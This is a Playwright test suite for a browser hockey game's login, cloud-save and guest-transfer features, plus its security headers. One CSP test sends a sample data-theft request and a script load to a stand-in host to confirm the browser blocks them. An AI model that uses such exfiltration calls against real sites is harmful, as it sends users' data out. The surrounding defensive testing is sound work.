"""The REAL 37 MB game file (not the small test page): boots, shows the login screen, logs in, saves the game's own data."""
import json, re, time
from lib import *
from common import *

SLOW = 120000
SMALL = {'width': 760, 'height': 520}


def real_page(env, ctx):
    p = env.page(ctx, goto=False)
    p.set_default_timeout(SLOW)
    p.goto(SITE + '/game.html', wait_until='domcontentloaded', timeout=SLOW)
    return p


def click_text(p, rx, timeout=SLOW / 1000):
    """Click a visible button by its text using the page itself (the 3D menu is slow in a software-rendered test browser)."""
    t0 = time.time()
    while time.time() - t0 < timeout:
        ok = p.evaluate("rx => { const r = new RegExp(rx, 'i'); const b = [...document.querySelectorAll('button')].find(x => r.test(x.textContent) && x.offsetParent !== null && !x.disabled); if (!b) return false; b.click(); return true; }", rx)
        if ok:
            return True
        time.sleep(0.4)
    raise TimeoutError('no visible button: ' + rx)


def wait_menu_or_first_launch(p, timeout=SLOW / 1000):
    """After a login the game reloads. It shows either its own first-launch screen (Play Now) or, when the
    account already made that choice (it is stored with the account), straight the menu."""
    t0 = time.time(); seen = None
    while time.time() - t0 < timeout:
        try:
            seen = p.evaluate("() => ({chip: !!document.querySelector('#c2c-chip'), play: [...document.querySelectorAll('button')].some(b => /play now/i.test(b.textContent))})")
        except Exception:
            seen = None          # the page is reloading
        if seen and (seen['chip'] or seen['play']):
            return seen
        time.sleep(1)
    return seen


def t_real_file_as_shipped(env):
    section('R01  Real game file, shipped config (no keys): plays as a guest, no login screen')
    env.reset(); env.mock.log.clear()
    ctx = env.context({}, viewport=SMALL); p = real_page(env, ctx)
    p.wait_for_selector('text=Play now', timeout=SLOW)
    check('R01 the game\'s own first screen appears; no login screen without keys', p.query_selector('#c2c-entry') is None)
    st = js(p, 'C2C.status()')
    check('R01 account features are off (accounts=false), guest identity', st['accounts'] is False and st['identity'] == 'guest', st)
    click_text(p, '^\\s*play now')
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    check('R01 the Account chip shows Guest in the real menu', (chip(p) or '').lower() == 'guest', chip(p))
    check('R01 no request was made to any Supabase address', not env.mock.log, env.mock.log[:3])
    check('R01 no uncaught page errors', not p.errs, p.errs)
    ctx.close()


def t_real_file_login_screen_and_guest(env):
    section('R02  Real game file with keys: login screen first, guest works, not shown again')
    env.reset()
    ctx = env.context(viewport=SMALL); p = real_page(env, ctx)
    p.wait_for_selector('#c2c-entry', timeout=SLOW)
    labels = [b.strip() for b in p.eval_on_selector_all('#c2c-entry button', 'els => els.map(e => e.textContent.replace(/\\s+/g," "))')]
    check('R02 the real game shows Continue with Google and Continue as Guest', all(any(w.lower() in l.lower() for l in labels) for w in ['Continue with Google', 'Continue as Guest']), labels)
    check('R02 ...and nothing else to sign in with (no e-mail, log in, create account, forgot password)', len(labels) == 2 and not any(re.search(r'continue with e-?mail|e-?mail (and|&) password|log ?in|sign ?in with e-?mail|create account|forgot|password', l, re.I) for l in labels), labels)
    check('R02 ...no text box on the first screen', p.query_selector('#c2c-entry input') is None)
    try:
        p.screenshot(path=str(SHOT_DIR / 'entry_screen_real_game.png'))
    except Exception:
        pass
    check('R02 the game logo is used on the login screen', js(p, "document.querySelector('#c2c-entry img.fz-logo') && document.querySelector('#c2c-entry img.fz-logo').naturalWidth > 0") is True)
    check('R02 the game\'s own screens did not start behind the login screen', js(p, "!document.querySelector('#menu .topbar .tb-right #c2c-chip')") is True)
    p.click('#c2c-guest')
    p.wait_for_selector('text=Play now', timeout=SLOW)
    click_text(p, '^\\s*play now')
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    check('R02 guest: the real menu opens and the chip says Guest', (chip(p) or '').lower() == 'guest', chip(p))
    p.reload(wait_until='domcontentloaded')
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    check('R02 after a reload the login screen is not shown again (the choice is remembered)', p.query_selector('#c2c-entry') is None)
    check('R02 no uncaught page errors', not p.errs, p.errs)
    ctx.close()


def t_real_file_account_save(env):
    section('R03  Real game file: sign in with Google, the game\'s own save is stored in the cloud and passes server checks')
    env.reset()
    email = uniq('real')
    ctx = env.context(viewport=SMALL); p = real_page(env, ctx)
    p.wait_for_selector('#c2c-entry', timeout=SLOW)
    sign_in_entry(env, p, email)
    wait_sel(p, 'text=Play now', timeout=SLOW / 1000)
    uid = uid_of(email)
    st = js(p, 'C2C.status()')
    check('R03 the real game comes back from Google and runs in the account', st['identity'] == 'user:' + uid and st['method'] == 'Google', st)
    click_text(p, '^\\s*play now')
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    for _ in range(20):
        st = js(p, 'C2C.status()')
        if st['slots'].get('profile'):
            break
        js(p, 'C2C.syncNow()'); time.sleep(2)
    wait_saved(p, 90)
    rows = {r[0]: r for r in dbq("select slot, revision, coins, length(data), summary from c2c.save_slots where user_id=%s", (uid,))}
    check('R03 the game\'s profile, settings and extras reached the server', {'profile', 'settings'} <= set(rows), list(rows))
    prof = rows.get('profile')
    check('R03 the real profile passes every server check (shape, size, hash, coin range)', prof and prof[3] > 1000 and prof[2] == 2000 and prof[4].get('players', 0) >= 10, prof)
    check('R03 chip shows the cloud state', 'saved' in (chip(p) or '').lower(), chip(p))
    errs1 = list(p.errs)
    ctx.close()                      # one 3D page at a time keeps the software-rendered test browser fast
    # a second browser (another device) gets the same team
    ctx2 = env.context(viewport=SMALL); p2 = real_page(env, ctx2)
    p2.wait_for_selector('#c2c-entry', timeout=SLOW)
    sign_in_entry(env, p2, email)
    # the first-launch choice (Play Now / Change Settings) is stored with the account, so the second device goes
    # straight to the menu; wait for whichever of the two screens the game shows
    seen = wait_menu_or_first_launch(p2)
    check('R03 the second device reaches the game (menu or first-launch screen) after logging in', bool(seen and (seen['chip'] or seen['play'])), seen)
    check('R03 the first-launch choice made on device 1 follows the account (not asked again on device 2)', bool(seen and seen['chip'] and not seen['play']), seen)
    prof2 = js(p2, 'JSON.parse(localStorage.getItem("c2c-hockey-save-v1"))')
    check('R03 another device logging in gets the same team from the cloud', prof2 and (prof2['team']['city'] + ' ' + prof2['team']['name']).strip() == prof[4]['team'], (prof2 and prof2.get('team'), prof[4]['team']))
    check('R03 no uncaught page errors on either device', not errs1 and not p2.errs, (errs1, p2.errs))
    ctx2.close()


def t_real_file_guest_to_account(env):
    section('R04  Real game file: guest progress moved into a new Google account')
    env.reset()
    email = uniq('realmove')
    ctx = env.context(viewport=SMALL); p = real_page(env, ctx)
    p.wait_for_selector('#c2c-entry', timeout=SLOW); p.click('#c2c-guest')
    p.wait_for_selector('text=Play now', timeout=SLOW); click_text(p, '^\\s*play now')
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    click_text(p, 'keep the random team')
    time.sleep(2.5)
    guest_profile = js(p, 'JSON.parse(localStorage.getItem("c2c-hockey-save-v1"))')
    gteam = (guest_profile['team']['city'] + ' ' + guest_profile['team']['name']).strip()
    # earn something so the guest progress is clearly meaningful: coins changed by "playing"
    js(p, "(() => { const o = JSON.parse(localStorage.getItem('c2c-hockey-save-v1')); o.coins = 3333; o.packsOpened = 2; o.updated = Date.now(); localStorage.setItem('c2c-hockey-save-v1', JSON.stringify(o)); })()")
    time.sleep(1.0)
    p.evaluate("document.querySelector('#c2c-chip').click()")
    p.wait_for_selector('#c2c-panel-google', timeout=SLOW)
    google_as(env, email)
    p.click('#c2c-panel-google')
    wait_sel(p, '#c2c-move', timeout=SLOW / 1000)
    check('R04 the real game offers to bring the guest progress along', 'guest progress' in (p.text_content('.c2c-card') or ''), (p.text_content('.c2c-card') or '')[:150])
    check('R04 the dialog names the guest team and coin count', gteam in p.text_content('.c2c-card') and '3,333' in p.text_content('.c2c-card'), p.text_content('.c2c-card')[:300])
    p.click('#c2c-move')
    seen = wait_menu_or_first_launch(p)
    check('R04 after the move the game goes straight to its menu (the guest had already chosen Play Now on this device)', bool(seen and seen['chip'] and not seen['play']), seen)
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    wait_saved(p, 90)
    # the guest copy is only marked as transferred after the server has been asked and has returned the same hashes
    p.wait_for_function("C2C.status().transfer === null", timeout=120000)
    uid = uid_of(email)
    row = server_slot(uid)
    check('R04 the server holds the guest\'s real profile (3333 coins, same team)', row and row[1] == 3333 and row[3].get('team') == gteam, row)
    now_profile = js(p, 'JSON.parse(localStorage.getItem("c2c-hockey-save-v1"))')
    check('R04 the game now plays the moved progress', now_profile['coins'] == 3333 and now_profile['packsOpened'] == 2, (now_profile['coins'], now_profile['packsOpened']))
    ids = js(p, 'C2C._test.identities()')
    check('R04 the guest copy stays in the safe store, marked as transferred', any(i['id'] == 'guest' and i.get('transferredTo') == uid for i in ids), [(i['id'], i.get('transferredTo')) for i in ids])
    check('R04 no uncaught page errors', not p.errs, p.errs)
    ctx.close()


# ------------------------------------------------------------------------------------------------ R05
CSP_PORT, FRAMER_PORT = 8767, 8768


def hosting_generator():
    for c in (HERE.parent / 'pkg' / 'hosting' / 'make_hosting_files.py', HERE.parent.parent / 'hosting' / 'make_hosting_files.py'):
        if c.exists():
            return c
    raise FileNotFoundError('hosting/make_hosting_files.py not found')


def hosting_headers_for_test():
    """Run the real hosting generator in a scratch folder and point its policy at the test servers."""
    import shutil, subprocess, tempfile
    d = Path(tempfile.mkdtemp(prefix='c2c-hosting-'))
    shutil.copy(hosting_generator(), d / 'make_hosting_files.py')
    subprocess.run([sys.executable, '-I', str(d / 'make_hosting_files.py'), '--supabase-url', 'https://abcdefgh.supabase.co'], check=True, capture_output=True, cwd=d)
    hdrs = {}
    in_all = False
    for line in (d / '_headers').read_text().splitlines():
        if line.startswith('/*') and not line.startswith('/*.'):
            in_all = True; continue
        if in_all and line.startswith('  ') and ': ' in line:
            k, v = line.strip().split(': ', 1); hdrs[k] = v
        elif in_all and line.strip() == '':
            break
    csp = hdrs['Content-Security-Policy'].replace('https://abcdefgh.supabase.co', SB).replace('; upgrade-insecure-requests', '')
    hdrs['Content-Security-Policy'] = csp
    return hdrs


CSP_INIT = ("window.__csp=[]; document.addEventListener('securitypolicyviolation', e => window.__csp.push({d: e.violatedDirective, b: e.blockedURI, "
            "s: String(e.sourceFile || '').slice(-60), l: e.lineNumber, sample: String(e.sample || '').slice(0, 80)}));")


def t_real_file_with_security_headers(env):
    section('R05  Real game file served WITH the security headers that hosting/make_hosting_files.py writes')
    env.reset()
    hdrs = hosting_headers_for_test()
    srv = make_site(CSP_PORT, {'/game.html': REAL_HTML}, headers=hdrs)
    framer_file = Path(os.environ.get('TMPDIR', '/tmp')) / 'c2c-framer.html'
    framer_file.write_text(f'<!doctype html><title>other site</title><iframe id="f" src="http://127.0.0.1:{CSP_PORT}/game.html" width="800" height="600"></iframe>')
    framer = make_site(FRAMER_PORT, {'/f.html': framer_file})
    try:
        origin = f'http://127.0.0.1:{CSP_PORT}'
        check('R05 the policy has the protective parts (no remote scripts, no framing, no plugins, limited connections)',
              all(w in hdrs['Content-Security-Policy'] for w in ["default-src 'self'", "frame-ancestors 'none'", "object-src 'none'", "base-uri 'none'", 'connect-src']) and 'unsafe-eval' not in hdrs['Content-Security-Policy'], hdrs['Content-Security-Policy'][:200])
        ctx = env.context({'__merge': True, 'siteUrl': origin}, init=CSP_INIT, viewport=SMALL)
        p = env.page(ctx, goto=False); p.set_default_timeout(SLOW)
        p.goto(origin + '/game.html', wait_until='domcontentloaded', timeout=SLOW)
        p.wait_for_selector('#c2c-entry', timeout=SLOW)
        email = uniq('csp')
        env.mock.allowed_redirects.append(origin)          # the fake Supabase may send the player back to this test site
        sign_in_entry(env, p, email)
        wait_sel(p, 'text=Play now', timeout=SLOW / 1000)
        uid = uid_of(email)
        click_text(p, '^\\s*play now')
        p.wait_for_selector('#c2c-chip', timeout=SLOW)
        for _ in range(20):
            st = js(p, 'C2C.status()')
            if st['slots'].get('profile'):
                break
            js(p, 'C2C.syncNow()'); time.sleep(2)
        wait_saved(p, 90)
        rows = {r[0]: r for r in dbq("select slot, revision from c2c.save_slots where user_id=%s", (uid,))}
        check('R05 Google sign-in (to Supabase and back) and cloud save work under the policy', {'profile', 'settings'} <= set(rows), list(rows))
        viol = js(p, 'window.__csp')
        check('R05 nothing the game or the account layer needs was blocked by the policy', not viol, viol[:6] if viol else viol)
        check('R05 no uncaught page errors under the policy', not p.errs, p.errs[:3])
        # a request to an address that is not on the list must be refused by the browser itself
        res = js(p, "fetch('https://example.invalid/steal?x=1').then(() => 'allowed', e => 'blocked: ' + e.message)")
        viol2 = js(p, 'window.__csp')
        check('R05 the browser refuses a connection to an address that is not on the list', str(res).startswith('blocked') and any('connect-src' in (v.get('d') or '') for v in viol2), (res, viol2[-2:]))
        res2 = js(p, "new Promise(r => { const s = document.createElement('script'); s.src = 'https://example.invalid/x.js'; s.onerror = () => r('blocked'); s.onload = () => r('loaded'); document.head.appendChild(s); setTimeout(() => r('no event'), 4000); })")
        viol3 = js(p, 'window.__csp')
        check('R05 the browser refuses a script from another website', any('script-src' in (v.get('d') or '') for v in viol3), (res2, viol3[-2:]))
        ctx.close()
        # the same page inside another site's frame must not run
        ctx2 = env.context({'__merge': True, 'siteUrl': origin}, viewport=SMALL)
        q = env.page(ctx2, goto=False); q.set_default_timeout(30000)
        q.goto(f'http://127.0.0.1:{FRAMER_PORT}/f.html', wait_until='domcontentloaded'); time.sleep(4)
        kids = [f for f in q.frames if f != q.main_frame]
        loaded = False
        for f in kids:
            try:
                loaded = loaded or f.evaluate("typeof window.C2C") == 'object'
            except Exception:
                pass
        check('R05 the game does not load inside another site\'s frame (frame-ancestors / X-Frame-Options)', not loaded, [f.url for f in kids])
        ctx2.close()
    finally:
        for s_ in (srv, framer):
            try: s_.shutdown()
            except Exception: pass


# ------------------------------------------------------------------------------------------------ R06
def t_real_file_as_delivered(env):
    """The file with ITS OWN settings line (no test settings injected). The Supabase address is made unreachable on purpose, so
    this proves, without touching the real project: the file points where it says it does, it carries only a public key,
    it contacts nothing else, and the game still plays as a guest when the server cannot be reached."""
    from urllib.parse import urlparse
    section('R06  Real game file exactly as delivered: its own settings line; the Supabase address is unreachable on purpose')
    env.reset()
    head = REAL_HTML.open('rb').read(300000).decode('utf-8', 'ignore')
    m = re.search(r'<script id="c2c-config">window\.C2C_CONFIG=window\.C2C_CONFIG\|\|(\{.*?\});</script>', head)
    cfg = json.loads(m.group(1)) if m else None
    check('R06 the settings line is present and readable', bool(cfg))
    if not cfg:
        return
    if not cfg.get('supabaseUrl'):
        check('R06 (nothing to test: this copy of the file has no Supabase address set)', True)
        return
    u = urlparse(cfg['supabaseUrl']); key = cfg['supabaseKey']
    check('R06 the address is a bare https Supabase address', u.scheme == 'https' and u.netloc.endswith('.supabase.co') and u.path in ('', '/'), cfg['supabaseUrl'])
    check('R06 the key in the file is a public key (sb_publishable_...), not a private one', key.startswith('sb_publishable_') and 'secret' not in key.lower() and 'service' not in key.lower(), key[:18] + '...')
    check('R06 production mode, payments off, version v44', cfg.get('env') == 'production' and cfg.get('paymentsEnabled') is False and cfg.get('gameVersion') == 'v44', cfg)
    check('R06 the settings line has only the Google-only settings (no e-mail, password or captcha settings)', set(cfg) == {'supabaseUrl', 'supabaseKey', 'siteUrl', 'multiplayerUrl', 'paymentsEnabled', 'gameVersion', 'env', 'googleLogin', 'googleLogoUrl', 'allowEmbeddingFrom'}, sorted(cfg))
    seen = []

    def handler(route):
        url = route.request.url
        if urlparse(url).netloc == f'127.0.0.1:{SITE_PORT}':
            route.continue_()
        else:
            seen.append(url)
            route.abort('connectionrefused')

    ctx = env.context(False, viewport=SMALL)
    ctx.route('**/*', handler)
    p = real_page(env, ctx)
    p.wait_for_selector('#c2c-entry', timeout=SLOW)
    check('R06 the page runs with the address from the file', js(p, 'window.C2C_CONFIG && window.C2C_CONFIG.supabaseUrl') == cfg['supabaseUrl'])
    st = js(p, 'C2C.status()')
    check('R06 accounts are on by the file\'s own settings (accounts=true)', st['accounts'] is True, st)
    time.sleep(3)
    p.click('#c2c-guest')
    p.wait_for_selector('text=Play now', timeout=SLOW)
    click_text(p, '^\\s*play now')
    p.wait_for_selector('#c2c-chip', timeout=SLOW)
    check('R06 server unreachable: the game still plays as a guest (the chip says Guest)', (chip(p) or '').lower() == 'guest', chip(p))
    hosts = sorted({urlparse(x).netloc for x in seen})
    allowed = {u.netloc, 'fonts.googleapis.com', 'fonts.gstatic.com'}
    check('R06 the game tried to reach no outside address except your Supabase project (and the font files it already used)', set(hosts) <= allowed, hosts)
    check('R06 the game did try the project address (it is really wired to it)', u.netloc in hosts, hosts)
    check('R06 no uncaught page errors', not p.errs, p.errs[:3])
    ctx.close()
